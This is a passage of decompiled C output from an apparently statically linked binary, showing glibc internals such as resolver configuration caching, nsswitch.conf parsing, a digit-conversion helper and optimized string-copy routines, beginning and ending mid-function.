        *(uint *)(local_1a0 + 4 + uVar16 * 8) = uVar22;
      }
    }
    else {
      local_1b0._0_8_ = local_1b0._0_8_ + 1;
      puVar2 = (uint *)(local_1a0 + uVar16 * 8);
      *puVar2 = uVar19;
      puVar2[1] = uVar22;
    }
  }
LAB_004ae027:
  *local_270 = bVar23;
  goto LAB_004adcfd;
code_r0x004add79:
  bVar23 = local_270[1];
  local_270 = local_270 + 1;
  if (bVar23 == 0) {
LAB_004add87:
    *local_270 = 0;
    iVar7 = FUN_0045c4a0(pbVar21,&local_254);
    uVar19 = local_254;
    if (iVar7 == 0) goto LAB_004ae027;
    goto LAB_004adfc7;
  }
  goto LAB_004add4b;
}

// ---- FUN_004aed40 @ 004aed40 ----

long * FUN_004aed40(void)

{
  long *plVar1;
  int iVar2;
  char cVar3;
  undefined1 (*pauVar4) [16];
  long *plVar5;
  long lVar6;
  long in_FS_OFFSET;
  bool bVar7;
  undefined1 local_88 [48];
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 uStack_30;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  cVar3 = FUN_004c47f0(local_88,"/etc/resolv.conf");
  if (cVar3 == '\0') {
LAB_004aeed0:
    plVar5 = (long *)0x0;
    goto LAB_004aeea3;
  }
  LOCK();
  bVar7 = DAT_00563fb8 == 0;
  if (bVar7) {
    DAT_00563fb8 = 1;
  }
  UNLOCK();
  if (!bVar7) {
    FUN_00433a80(&DAT_00563fb8);
  }
  if (DAT_00563fc0 == (undefined1 (*) [16])0x0) {
    pauVar4 = (undefined1 (*) [16])FUN_0043d690(1,0x58);
    if (pauVar4 == (undefined1 (*) [16])0x0) {
      FUN_004ae640();
      goto LAB_004aeed0;
    }
    DAT_00563fc0 = pauVar4;
    *(undefined8 *)pauVar4[1] = 0;
    *pauVar4 = (undefined1  [16])0x0;
    if (*(long *)pauVar4[2] != 0) goto LAB_004aed9c;
LAB_004aee00:
    plVar5 = (long *)FUN_004ad560(0);
    if (plVar5 == (long *)0x0) goto LAB_004aedba;
    plVar1 = *(long **)pauVar4[2];
    if (plVar1 != (long *)0x0) {
      if (*plVar1 == 0) {
        FUN_004ae670();
      }
      lVar6 = *plVar1 + -1;
      if (lVar6 == 0) {
        FUN_0043c9f0();
      }
      else {
        *plVar1 = lVar6;
      }
    }
    *(long **)pauVar4[2] = plVar5;
    cVar3 = FUN_004c4720(local_88,&local_58);
    if (cVar3 == '\0') {
      *(undefined8 *)(pauVar4[2] + 8) = 0xffffffffffffffff;
    }
    else {
      *(undefined8 *)(pauVar4[2] + 8) = local_58;
      *(undefined8 *)pauVar4[3] = uStack_50;
      *(undefined8 *)(pauVar4[3] + 8) = local_48;
      *(undefined8 *)pauVar4[4] = uStack_40;
      *(undefined8 *)(pauVar4[4] + 8) = local_38;
      *(undefined8 *)pauVar4[5] = uStack_30;
    }
LAB_004aee7d:
    if (*plVar5 == 0) {
      FUN_004200d0("conf->__refcount > 0","resolv_conf.c",0xa7,"__resolv_conf_get_current");
    }
    lVar6 = *plVar5 + 1;
    *plVar5 = lVar6;
    if (lVar6 == 0) {
      FUN_004200d0("conf->__refcount > 0","resolv_conf.c",0xa9,"__resolv_conf_get_current");
    }
  }
  else {
    pauVar4 = DAT_00563fc0;
    if (*(long *)DAT_00563fc0[2] == 0) goto LAB_004aee00;
LAB_004aed9c:
    cVar3 = FUN_004c4720(local_88,pauVar4[2] + 8);
    if (cVar3 == '\0') goto LAB_004aee00;
    plVar5 = *(long **)pauVar4[2];
    if (plVar5 != (long *)0x0) goto LAB_004aee7d;
LAB_004aedba:
    plVar5 = (long *)0x0;
  }
  iVar2 = DAT_00563fb8;
  LOCK();
  DAT_00563fb8 = 0;
  UNLOCK();
  if (1 < iVar2) {
    FUN_00433b40(&DAT_00563fb8);
  }
LAB_004aeea3:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return plVar5;
}

// ---- FUN_004b0ba0 @ 004b0ba0 ----

undefined8 FUN_004b0ba0(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  int *piVar1;
  ushort uVar2;
  undefined4 uVar3;
  char cVar4;
  int iVar5;
  undefined8 uVar6;
  uint *puVar7;
  long lVar8;
  ulong uVar9;
  char *pcVar10;
  undefined8 *puVar11;
  char *pcVar12;
  char *pcVar13;
  char *pcVar14;
  ulong uVar15;
  byte *pbVar16;
  long in_FS_OFFSET;
  bool bVar17;
  byte bVar18;
  char *local_1d8;
  undefined8 local_1d0;
  undefined1 local_1c8 [48];
  long local_198;
  long local_190;
  undefined8 local_108;
  undefined8 uStack_100;
  undefined8 local_f8;
  undefined8 uStack_f0;
  undefined8 local_e8;
  undefined8 uStack_e0;
  long local_d8 [4];
  long local_b8;
  undefined8 uStack_b0;
  undefined8 local_a8;
  undefined8 uStack_a0;
  undefined8 local_98;
  long lStack_90;
  long local_88;
  undefined8 uStack_80;
  undefined8 local_78;
  undefined8 uStack_70;
  undefined8 local_68;
  long lStack_60;
  long local_58;
  undefined8 uStack_50;
  long local_40;
  
  bVar18 = 0;
  param_3 = param_3 & 0xffffffff;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (*(int *)(param_1 + 0x17) == 0) {
    cVar4 = FUN_004c47f0(local_1c8,"/etc/nsswitch.conf");
    if (cVar4 != '\0') {
      piVar1 = (int *)(param_1 + 0x18);
      LOCK();
      iVar5 = *piVar1;
      if (iVar5 == 0) {
        *piVar1 = 1;
      }
      UNLOCK();
      if (iVar5 != 0) {
        FUN_00433a80(piVar1);
      }
      cVar4 = FUN_004c4720(local_1c8,param_1);
      if (cVar4 != '\0') {
        uVar6 = param_1[param_3 + 6];
LAB_004b0ccc:
        *param_2 = uVar6;
        LOCK();
        iVar5 = *piVar1;
        *piVar1 = 0;
        UNLOCK();
        if (1 < iVar5) {
          FUN_00433b40(piVar1);
        }
        goto LAB_004b0bde;
      }
      iVar5 = FUN_0045a040(&DAT_00517e59,&local_198);
      if (param_1[param_3 + 6] == 0) {
        if (iVar5 == 0) goto LAB_004b119d;
      }
      else {
        if ((iVar5 != 0) ||
           ((param_1[0x19] != 0 &&
            ((param_1[0x19] != local_190 ||
             (bVar17 = local_198 != param_1[0x1a], local_198 = param_1[0x1a], bVar17)))))) {
          *(undefined4 *)(param_1 + 0x17) = 1;
          uVar6 = param_1[param_3 + 6];
          goto LAB_004b0ccc;
        }
LAB_004b119d:
        param_1[0x19] = local_190;
        param_1[0x1a] = local_198;
      }
      LOCK();
      iVar5 = *piVar1;
      *piVar1 = 0;
      UNLOCK();
      if (1 < iVar5) {
        FUN_00433b40(piVar1);
      }
      puVar11 = &local_108;
      for (lVar8 = 0x18; lVar8 != 0; lVar8 = lVar8 + -1) {
        *puVar11 = 0;
        puVar11 = puVar11 + (ulong)bVar18 * -2 + 1;
      }
      puVar7 = (uint *)FUN_0042bf70("/etc/nsswitch.conf",&DAT_00516efc);
      if (puVar7 == (uint *)0x0) {
        if ((*(uint *)(in_FS_OFFSET + -0x18) < 0x29) &&
           ((0x10000302006U >> ((ulong)*(uint *)(in_FS_OFFSET + -0x18) & 0x3f) & 1) != 0)) {
LAB_004b0f9a:
          if (local_58 == 0) {
            local_58 = local_88;
          }
          if (lStack_60 == 0) {
            lStack_60 = lStack_90;
          }
          if (local_b8 == 0) {
            local_b8 = local_d8[2];
          }
          pbVar16 = &DAT_00535d30;
          puVar11 = &local_108;
          do {
            if (puVar11[6] == 0) {
              uVar6 = (*(code *)(&DAT_00535c20 + *(int *)(&DAT_00535c20 + (ulong)*pbVar16 * 4)))();
              return uVar6;
            }
            puVar11 = puVar11 + 1;
            pbVar16 = pbVar16 + 1;
          } while (puVar11 != &uStack_80);
          cVar4 = FUN_004c48d0(&local_108,puVar7);
          if (puVar7 != (uint *)0x0) {
            uVar3 = *(undefined4 *)(in_FS_OFFSET + -0x18);
            FUN_0042b970(puVar7);
            *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar3;
          }
          if (cVar4 != '\0') {
            cVar4 = FUN_004c4720(&local_108,local_1c8);
            if (cVar4 == '\0') {
              local_108 = 0xffffffffffffffff;
            }
            LOCK();
            iVar5 = *piVar1;
            if (iVar5 == 0) {
              *piVar1 = 1;
            }
            UNLOCK();
            if (iVar5 != 0) {
              FUN_00433a80(piVar1);
            }
            if (*(int *)(param_1 + 0x17) == 0) {
              *param_1 = local_108;
              param_1[1] = uStack_100;
              param_1[2] = local_f8;
              param_1[3] = uStack_f0;
              param_1[4] = local_e8;
              param_1[5] = uStack_e0;
              param_1[6] = local_d8[0];
              param_1[7] = local_d8[1];
              param_1[8] = local_d8[2];
              param_1[9] = local_d8[3];
              param_1[10] = local_b8;
              param_1[0xb] = uStack_b0;
              param_1[0xc] = local_a8;
              param_1[0xd] = uStack_a0;
              param_1[0xe] = local_98;
              param_1[0xf] = lStack_90;
              param_1[0x10] = local_88;
              param_1[0x11] = uStack_80;
              param_1[0x12] = local_78;
              param_1[0x13] = uStack_70;
              param_1[0x14] = local_68;
              param_1[0x15] = lStack_60;
              param_1[0x16] = local_58;
              param_1[0x17] = uStack_50;
            }
            uVar6 = param_1[param_3 + 6];
            goto LAB_004b0ccc;
          }
        }
      }
      else {
        *puVar7 = *puVar7 | 0x8000;
        local_1d8 = (char *)0x0;
        local_1d0 = 0;
LAB_004b0da0:
        lVar8 = FUN_00494320(&local_1d8,&local_1d0,puVar7);
        if ((*puVar7 & 0x20) == 0) {
          if ((*puVar7 & 0x10) != 0) {
            FUN_0043c9f0(local_1d8);
            goto LAB_004b0f9a;
          }
          if (lVar8 < 1) {
            FUN_004200d0("ret > 0","nss_database.c",0x11c,"nss_database_reload_1");
          }
          lVar8 = *(long *)(in_FS_OFFSET + -0x40);
          pcVar10 = local_1d8;
          while( true ) {
            uVar9 = (ulong)*pcVar10;
            uVar2 = *(ushort *)(lVar8 + uVar9 * 2);
            if ((uVar2 & 0x2000) == 0) break;
            pcVar10 = pcVar10 + 1;
          }
          pcVar13 = pcVar10;
          if (*pcVar10 != '\0') {
            while (((uVar2 & 0x2000) == 0 && ((char)uVar9 != ':'))) {
              bVar18 = pcVar13[1];
              uVar9 = (ulong)bVar18;
              pcVar13 = pcVar13 + 1;
              if (bVar18 == 0) goto LAB_004b0da0;
              uVar2 = *(ushort *)(lVar8 + (long)(char)bVar18 * 2);
            }
            if (pcVar13 != pcVar10) {
              cVar4 = *pcVar13;
              pcVar14 = pcVar13;
              if (cVar4 != '\0') {
                while (((*(byte *)(lVar8 + 1 + (long)cVar4 * 2) & 0x20) != 0 ||
                       (pcVar13 = pcVar14, cVar4 == ':'))) {
                  cVar4 = pcVar14[1];
                  pcVar13 = pcVar14 + 1;
                  *pcVar14 = '\0';
                  if (cVar4 == '\0') break;
                  lVar8 = *(long *)(in_FS_OFFSET + -0x40);
                  pcVar14 = pcVar13;
                }
              }
              pcVar14 = "aliases";
              uVar9 = 0x11;
              do {
                while( true ) {
                  uVar15 = uVar9 >> 1;
                  pcVar12 = pcVar14 + uVar15 * 0xe;
                  iVar5 = thunk_FUN_0043eb60(pcVar10,pcVar12);
                  if (iVar5 == 0) {
                    iVar5 = (int)((long)(pcVar12 + -0x535c40) >> 1) * -0x49249249;
                    if (-1 < iVar5) {
                      lVar8 = FUN_004c6920(pcVar13);
                      if (lVar8 == 0) goto LAB_004b0f4a;
                      local_d8[iVar5] = lVar8;
                    }
                    goto LAB_004b0da0;
                  }
                  if (iVar5 < 1) break;
                  uVar9 = uVar9 - 1 >> 1;
                  if (uVar9 == 0) goto LAB_004b0da0;
                  pcVar14 = pcVar12 + 0xe;
                }
                uVar9 = uVar15;
              } while (uVar15 != 0);
            }
          }
          goto LAB_004b0da0;
        }
LAB_004b0f4a:
        FUN_0043c9f0(local_1d8);
        uVar3 = *(undefined4 *)(in_FS_OFFSET + -0x18);
        FUN_0042b970(puVar7);
        *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar3;
      }
    }
    uVar6 = 0;
  }
  else {
    *param_2 = param_1[param_3 + 6];
LAB_004b0bde:
    uVar6 = 1;
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar6;
}

// ---- FUN_004b16c0 @ 004b16c0 ----

void FUN_004b16c0(char *param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  
  puVar3 = DAT_00563fc8;
  if (*param_1 == '\0') {
    if (DAT_00563fc8 != (undefined8 *)0x0) {
      DAT_00563fc8 = (undefined8 *)0x0;
    }
    return;
  }
  if (DAT_00563fc8 != (undefined8 *)0x0) {
    uVar1 = *(undefined8 *)(param_1 + 0x10);
    *DAT_00563fc8 = *(undefined8 *)(param_1 + 8);
    puVar3[1] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x20);
    puVar3[2] = *(undefined8 *)(param_1 + 0x18);
    puVar3[3] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x30);
    puVar3[4] = *(undefined8 *)(param_1 + 0x28);
    puVar3[5] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x40);
    puVar3[6] = *(undefined8 *)(param_1 + 0x38);
    puVar3[7] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x50);
    puVar3[8] = *(undefined8 *)(param_1 + 0x48);
    puVar3[9] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x60);
    puVar3[10] = *(undefined8 *)(param_1 + 0x58);
    puVar3[0xb] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x70);
    puVar3[0xc] = *(undefined8 *)(param_1 + 0x68);
    puVar3[0xd] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x80);
    puVar3[0xe] = *(undefined8 *)(param_1 + 0x78);
    puVar3[0xf] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0x90);
    puVar3[0x10] = *(undefined8 *)(param_1 + 0x88);
    puVar3[0x11] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0xa0);
    puVar3[0x12] = *(undefined8 *)(param_1 + 0x98);
    puVar3[0x13] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0xb0);
    puVar3[0x14] = *(undefined8 *)(param_1 + 0xa8);
    puVar3[0x15] = uVar1;
    uVar1 = *(undefined8 *)(param_1 + 0xb8);
    uVar2 = *(undefined8 *)(param_1 + 0xc0);
    *(undefined4 *)(puVar3 + 0x18) = 0;
    puVar3[0x16] = uVar1;
    puVar3[0x17] = uVar2;
    return;
  }
  FUN_004200d0("local != NULL","nss_database.c",0x20b,"__nss_database_fork_subprocess");
}

// ---- FUN_004bc240 @ 004bc240 ----

uint FUN_004bc240(int *param_1)

{
  int iVar1;
  undefined8 *puVar2;
  long lVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  long lVar6;
  byte bVar7;
  
  if ((*param_1 != 0) && (param_1[1] == 0x66)) {
    iVar1 = param_1[2];
    param_1[2] = iVar1 + -1;
    if (0 < iVar1) {
      return 0x30;
    }
  }
  lVar3 = *(long *)(param_1 + 6);
  lVar6 = *(long *)(param_1 + 4);
  if (*(long *)(param_1 + 10) == 0) {
    puVar2 = (undefined8 *)(lVar6 + (lVar3 + -1) * 8);
    uVar4 = *puVar2;
    uVar5 = FUN_0048f7a0(lVar6,lVar6,lVar3 + -1,10);
    *puVar2 = uVar5;
    return (int)uVar4 + 0x30;
  }
  if (lVar3 < *(long *)(param_1 + 10)) {
    bVar7 = 0x30;
LAB_004bc27e:
    lVar3 = FUN_0048f7a0(lVar6,lVar6,lVar3,10);
    if (lVar3 != 0) {
      lVar6 = *(long *)(param_1 + 6);
      *(long *)(param_1 + 6) = lVar6 + 1;
      *(long *)(*(long *)(param_1 + 4) + lVar6 * 8) = lVar3;
    }
    return (uint)bVar7;
  }
  uVar4 = FUN_004cce60(*(undefined8 *)(param_1 + 0xc),0,lVar6,lVar3,*(undefined8 *)(param_1 + 8));
  puVar2 = *(undefined8 **)(param_1 + 0xc);
  puVar2[*(long *)(param_1 + 6) - *(long *)(param_1 + 10)] = uVar4;
  lVar3 = *(long *)(param_1 + 10);
  uVar4 = *puVar2;
  *(long *)(param_1 + 6) = lVar3;
  if (lVar3 != 0) {
    lVar6 = *(long *)(param_1 + 4);
    do {
      if (*(long *)(lVar6 + -8 + lVar3 * 8) != 0) {
        lVar3 = *(long *)(param_1 + 6);
        bVar7 = (char)uVar4 + 0x30;
        goto LAB_004bc27e;
      }
      lVar3 = lVar3 + -1;
      *(long *)(param_1 + 6) = lVar3;
    } while (lVar3 != 0);
  }
  param_1[6] = 1;
  param_1[7] = 0;
  return (int)uVar4 + 0x30;
}

// ---- FUN_004c22b0 @ 004c22b0 ----

ulong * FUN_004c22b0(ulong *param_1,ulong *param_2)

{
  char cVar2;
  ulong uVar1;
  int iVar3;
  ulong *puVar4;
  ulong *puVar5;
  
  puVar4 = param_1;
  if (((ulong)param_2 & 7) != 0) {
    iVar3 = 8 - ((uint)param_2 & 7);
    do {
      uVar1 = *param_2;
      *(char *)puVar4 = (char)uVar1;
      if ((char)uVar1 == '\0') {
        return param_1;
      }
      param_2 = (ulong *)((long)param_2 + 1);
      puVar4 = (ulong *)((long)puVar4 + 1);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
  }
  while( true ) {
    uVar1 = *param_2;
    puVar5 = puVar4;
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar4 = uVar1;
    puVar5 = puVar4 + 1;
    uVar1 = param_2[1];
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar5 = puVar4 + 2;
    uVar1 = param_2[2];
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar5 = puVar4 + 3;
    uVar1 = param_2[3];
    param_2 = param_2 + 4;
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar4 = puVar4 + 4;
  }
  for (; (*(char *)puVar5 = (char)uVar1, (char)uVar1 != '\0' &&
         (cVar2 = (char)(uVar1 >> 8), *(char *)((long)puVar5 + 1) = cVar2, cVar2 != '\0'));
      uVar1 = uVar1 >> 0x10) {
    puVar5 = (ulong *)((long)puVar5 + 2);
  }
  return param_1;
}

// ---- FUN_004c23a0 @ 004c23a0 ----

void FUN_004c23a0(undefined1 (*param_1) [16],undefined1 (*param_2) [16])

{
  long lVar1;
  bool bVar2;
  ushort uVar3;
  ushort uVar4;
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [11];
  undefined1 auVar10 [11];
  undefined1 auVar11 [12];
  undefined1 auVar12 [12];
  undefined1 auVar13 [13];
  undefined1 auVar14 [13];
  undefined1 auVar15 [14];
  undefined1 auVar16 [14];
  char cVar17;
  char cVar18;
  char cVar19;
  char cVar20;
  char cVar21;
  char cVar22;
  char cVar23;
  char cVar24;
  char cVar25;
  char cVar26;
  char cVar27;
  char cVar28;
  char cVar29;
  char cVar30;
  char cVar31;
  undefined8 uVar32;
  ulong uVar33;
  long lVar34;
  ulong uVar35;
  char *pcVar36;
  ulong uVar37;
  byte *pbVar38;
  byte *pbVar39;
  byte *pbVar40;
  byte *pbVar41;
  undefined1 auVar42 [16];
  undefined1 auVar43 [16];
  undefined1 auVar44 [16];
  undefined1 auVar45 [16];
  undefined1 auVar46 [16];
  undefined1 auVar47 [16];
  undefined1 auVar48 [16];
  undefined1 auVar49 [16];
  undefined1 auVar50 [16];
  undefined1 auVar51 [16];
  undefined1 auVar52 [16];
  undefined1 auVar53 [16];
  undefined1 auVar54 [16];
  byte bVar55;
  byte bVar56;
  byte bVar57;
  byte bVar58;
  byte bVar59;
  byte bVar60;
  byte bVar61;
  byte bVar62;
  byte bVar63;
  byte bVar64;
  byte bVar65;
  byte bVar66;
  byte bVar67;
  byte bVar68;
  byte bVar69;
  byte bVar70;
  byte bVar71;
  char cVar72;
  byte bVar73;
  char cVar74;
  byte bVar75;
  char cVar76;
  byte bVar77;
  char cVar78;
  byte bVar79;
  char cVar80;
  byte bVar81;
  char cVar82;
  byte bVar83;
  char cVar84;
  byte bVar85;
  char cVar86;
  byte bVar87;
  char cVar88;
  byte bVar89;
  char cVar90;
  byte bVar91;
  char cVar92;
  byte bVar93;
  char cVar94;
  byte bVar95;
  char cVar96;
  byte bVar97;
  char cVar98;
  byte bVar99;
  char cVar100;
  byte bVar101;
  char cVar102;
  byte bVar103;
  byte bVar104;
  byte bVar105;
  byte bVar106;
  byte bVar107;
  byte bVar108;
  byte bVar109;
  byte bVar110;
  byte bVar111;
  byte bVar112;
  byte bVar113;
  byte bVar114;
  byte bVar115;
  byte bVar116;
  byte bVar117;
  byte bVar118;
  byte bVar119;
  byte bVar120;
  byte bVar121;
  byte bVar122;
  byte bVar123;
  byte bVar124;
  byte bVar125;
  byte bVar126;
  byte bVar127;
  byte bVar128;
  byte bVar129;
  byte bVar130;
  byte bVar131;
  byte bVar132;
  byte bVar133;
  byte bVar134;
  byte bVar135;
  byte bVar136;
  byte bVar137;
  byte bVar138;
  byte bVar139;
  byte bVar140;
  byte bVar141;
  byte bVar142;
  byte bVar143;
  byte bVar144;
  byte bVar145;
  byte bVar146;
  byte bVar147;
  byte bVar148;
  byte bVar149;
  byte bVar150;
  byte bVar151;
  byte bVar152;
  byte bVar153;
  byte bVar154;
  byte bVar155;
  byte bVar156;
  byte bVar157;
  byte bVar158;
  byte bVar159;
  byte bVar160;
  byte bVar161;
  byte bVar162;
  byte bVar163;
  byte bVar164;
  byte bVar165;
  byte bVar166;
  
  if (((ulong)param_2 & 0x3f) < 0x21) {
    auVar52 = *param_2;
    auVar43 = param_2[1];
    auVar51[0] = -(auVar52[0] == '\0');
    auVar51[1] = -(auVar52[1] == '\0');
    auVar51[2] = -(auVar52[2] == '\0');
    auVar51[3] = -(auVar52[3] == '\0');
    auVar51[4] = -(auVar52[4] == '\0');
    auVar51[5] = -(auVar52[5] == '\0');
    auVar51[6] = -(auVar52[6] == '\0');
    auVar51[7] = -(auVar52[7] == '\0');
    auVar51[8] = -(auVar52[8] == '\0');
    auVar51[9] = -(auVar52[9] == '\0');
    auVar51[10] = -(auVar52[10] == '\0');
    auVar51[0xb] = -(auVar52[0xb] == '\0');
    auVar51[0xc] = -(auVar52[0xc] == '\0');
    auVar51[0xd] = -(auVar52[0xd] == '\0');
    auVar51[0xe] = -(auVar52[0xe] == '\0');
    auVar51[0xf] = -(auVar52[0xf] == '\0');
    uVar33 = (ulong)(ushort)((ushort)(SUB161(auVar51 >> 7,0) & 1) |
                             (ushort)(SUB161(auVar51 >> 0xf,0) & 1) << 1 |
                             (ushort)(SUB161(auVar51 >> 0x17,0) & 1) << 2 |
                             (ushort)(SUB161(auVar51 >> 0x1f,0) & 1) << 3 |
                             (ushort)(SUB161(auVar51 >> 0x27,0) & 1) << 4 |
                             (ushort)(SUB161(auVar51 >> 0x2f,0) & 1) << 5 |
                             (ushort)(SUB161(auVar51 >> 0x37,0) & 1) << 6 |
                             (ushort)(SUB161(auVar51 >> 0x3f,0) & 1) << 7 |
                             (ushort)(SUB161(auVar51 >> 0x47,0) & 1) << 8 |
                             (ushort)(SUB161(auVar51 >> 0x4f,0) & 1) << 9 |
                             (ushort)(SUB161(auVar51 >> 0x57,0) & 1) << 10 |
                             (ushort)(SUB161(auVar51 >> 0x5f,0) & 1) << 0xb |
                             (ushort)(SUB161(auVar51 >> 0x67,0) & 1) << 0xc |
                             (ushort)(SUB161(auVar51 >> 0x6f,0) & 1) << 0xd |
                             (ushort)(SUB161(auVar51 >> 0x77,0) & 1) << 0xe |
                            (ushort)(auVar51[0xf] >> 7) << 0xf);
    if (uVar33 == 0) {
      auVar42[0] = -(auVar51[0] == auVar43[0]);
      auVar42[1] = -(auVar51[1] == auVar43[1]);
      auVar42[2] = -(auVar51[2] == auVar43[2]);
      auVar42[3] = -(auVar51[3] == auVar43[3]);
      auVar42[4] = -(auVar51[4] == auVar43[4]);
      auVar42[5] = -(auVar51[5] == auVar43[5]);
      auVar42[6] = -(auVar51[6] == auVar43[6]);
      auVar42[7] = -(auVar51[7] == auVar43[7]);
      auVar42[8] = -(auVar51[8] == auVar43[8]);
      auVar42[9] = -(auVar51[9] == auVar43[9]);
      auVar42[10] = -(auVar51[10] == auVar43[10]);
      auVar42[0xb] = -(auVar51[0xb] == auVar43[0xb]);
      auVar42[0xc] = -(auVar51[0xc] == auVar43[0xc]);
      auVar42[0xd] = -(auVar51[0xd] == auVar43[0xd]);
      auVar42[0xe] = -(auVar51[0xe] == auVar43[0xe]);
      auVar42[0xf] = -(auVar51[0xf] == auVar43[0xf]);
      *param_1 = auVar52;
      uVar33 = (ulong)(ushort)((ushort)(SUB161(auVar42 >> 7,0) & 1) |
                               (ushort)(SUB161(auVar42 >> 0xf,0) & 1) << 1 |
                               (ushort)(SUB161(auVar42 >> 0x17,0) & 1) << 2 |
                               (ushort)(SUB161(auVar42 >> 0x1f,0) & 1) << 3 |
                               (ushort)(SUB161(auVar42 >> 0x27,0) & 1) << 4 |
                               (ushort)(SUB161(auVar42 >> 0x2f,0) & 1) << 5 |
                               (ushort)(SUB161(auVar42 >> 0x37,0) & 1) << 6 |
                               (ushort)(SUB161(auVar42 >> 0x3f,0) & 1) << 7 |
                               (ushort)(SUB161(auVar42 >> 0x47,0) & 1) << 8 |
                               (ushort)(SUB161(auVar42 >> 0x4f,0) & 1) << 9 |
                               (ushort)(SUB161(auVar42 >> 0x57,0) & 1) << 10 |
                               (ushort)(SUB161(auVar42 >> 0x5f,0) & 1) << 0xb |
                               (ushort)(SUB161(auVar42 >> 0x67,0) & 1) << 0xc |
                               (ushort)(SUB161(auVar42 >> 0x6f,0) & 1) << 0xd |
                               (ushort)(SUB161(auVar42 >> 0x77,0) & 1) << 0xe |
                              (ushort)(auVar42[0xf] >> 7) << 0xf);
      if (uVar33 == 0) goto LAB_004c2400;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
    }
    lVar34 = 0;
    if (uVar33 != 0) {
      for (; (uVar33 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
      }
    }
    (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
              (param_1,param_2,lVar34,&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4));
    return;
  }
  pcVar36 = (char *)((ulong)param_2 & 0xfffffffffffffff0);
  uVar33 = (ulong)param_2 & 0xf;
  auVar52[0] = -(*pcVar36 == '\0');
  auVar52[1] = -(pcVar36[1] == '\0');
  auVar52[2] = -(pcVar36[2] == '\0');
  auVar52[3] = -(pcVar36[3] == '\0');
  auVar52[4] = -(pcVar36[4] == '\0');
  auVar52[5] = -(pcVar36[5] == '\0');
  auVar52[6] = -(pcVar36[6] == '\0');
  auVar52[7] = -(pcVar36[7] == '\0');
  auVar52[8] = -(pcVar36[8] == '\0');
  auVar52[9] = -(pcVar36[9] == '\0');
  auVar52[10] = -(pcVar36[10] == '\0');
  auVar52[0xb] = -(pcVar36[0xb] == '\0');
  auVar52[0xc] = -(pcVar36[0xc] == '\0');
  auVar52[0xd] = -(pcVar36[0xd] == '\0');
  auVar52[0xe] = -(pcVar36[0xe] == '\0');
  auVar52[0xf] = -(pcVar36[0xf] == '\0');
  uVar3 = (ushort)((ushort)(SUB161(auVar52 >> 7,0) & 1) |
                   (ushort)(SUB161(auVar52 >> 0xf,0) & 1) << 1 |
                   (ushort)(SUB161(auVar52 >> 0x17,0) & 1) << 2 |
                   (ushort)(SUB161(auVar52 >> 0x1f,0) & 1) << 3 |
                   (ushort)(SUB161(auVar52 >> 0x27,0) & 1) << 4 |
                   (ushort)(SUB161(auVar52 >> 0x2f,0) & 1) << 5 |
                   (ushort)(SUB161(auVar52 >> 0x37,0) & 1) << 6 |
                   (ushort)(SUB161(auVar52 >> 0x3f,0) & 1) << 7 |
                   (ushort)(SUB161(auVar52 >> 0x47,0) & 1) << 8 |
                   (ushort)(SUB161(auVar52 >> 0x4f,0) & 1) << 9 |
                   (ushort)(SUB161(auVar52 >> 0x57,0) & 1) << 10 |
                   (ushort)(SUB161(auVar52 >> 0x5f,0) & 1) << 0xb |
                   (ushort)(SUB161(auVar52 >> 0x67,0) & 1) << 0xc |
                   (ushort)(SUB161(auVar52 >> 0x6f,0) & 1) << 0xd |
                   (ushort)(SUB161(auVar52 >> 0x77,0) & 1) << 0xe |
                  (ushort)(auVar52[0xf] >> 7) << 0xf) >> (sbyte)uVar33;
  if (uVar3 != 0) {
    lVar34 = 0;
    if (uVar3 != 0) {
      for (; (uVar3 >> lVar34 & 1) == 0; lVar34 = lVar34 + 1) {
      }
    }
    (*(code *)(&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4)))
              (param_1,pcVar36 + uVar33,lVar34,&DAT_00536fa4 + *(int *)(&DAT_00536fa4 + lVar34 * 4))
    ;
    return;
  }
  auVar42[0] = -(pcVar36[0x10] == '\0');
  auVar42[1] = -(pcVar36[0x11] == '\0');
  auVar42[2] = -(pcVar36[0x12] == '\0');
  auVar42[3] = -(pcVar36[0x13] == '\0');
